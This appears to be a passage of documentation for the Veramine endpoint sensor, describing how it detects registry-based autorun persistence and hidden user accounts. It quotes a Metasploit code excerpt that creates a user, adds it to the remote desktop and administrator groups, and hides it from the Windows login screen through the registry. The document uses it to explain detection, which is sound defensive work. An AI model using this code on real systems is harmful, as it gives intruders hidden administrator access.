## Detecting the creation of registry-based autoruns

In many cases (but now always), attackers desire to persist beyond a reboot that will terminate any running processes.  Malicious software often chooses to do this by writing to the registry at specific autostart execution points.  The Microsoft SysInternals Autoruns tool ([[https://technet.microsoft.com/en-us/sysinternals/bb963902.aspx]]) is a helpful way to get a current snapshot of all the currently active autoruns.  The Veramine sensor sends metadata about registry writes to the server and the rules-based detection algorithm evaluates those to determine if any created a new autorun.

The current algorithm flags the most common registry-based autorun writes but this algorithm does not attempt to make a determination about the trustworthiness of the software performing this registry write.  Here is an example of malicious autorun creation:

[[images/e6-1.png]]

Here we see a similar registry key written but this time by legitimate, authorized software:

[[images/e6-2.png]]

Thankfully, the creation of registry-based autoruns is not super common so this detection algorithm does not generate a huge amount of noise.

## Detecting of registry-based user hiding

Attackers sometimes attempt to surreptitiously add a new user and then prevent that new user from appearing in the Windows user list.  Metasploit has built-in support for this user-hiding mechanism:


		print_status "\tAdding User: #{username} with Password: #{password}"
		begin
			addusr_out = cmd_exec("cmd.exe", "/c net user #{username} #{password} /add")
			if addusr_out =~ /success/i
				file_local_write(cleanup_rc,"execute -H -f cmd.exe -a \"/c net user #{username} /delete\"")
				print_status "\tAdding User: #{username} to local group '#{rdu}'"
				cmd_exec("cmd.exe","/c net localgroup \"#{rdu}\" #{username} /add")

				print_status "\tHiding user from Windows Login screen"
				hide_user_key = 'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\SpecialAccounts\\UserList'
				registry_setvaldata(hide_user_key,username,0,"REG_DWORD")
				file_local_write(@dest,"reg deleteval -k HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\ NT\\\\CurrentVersion\\\\Winlogon\\\\SpecialAccounts\\\\UserList -v #{username}")
				print_status "\tAdding User: #{username} to local group '#{admin}'"
				cmd_exec("cmd.exe","/c net localgroup #{admin}  #{username} /add")
				print_status "You can now login with the created user"

The Veramine rules-based detection engine detects processes attempting to hide users from the Windows Welcome screen in this way.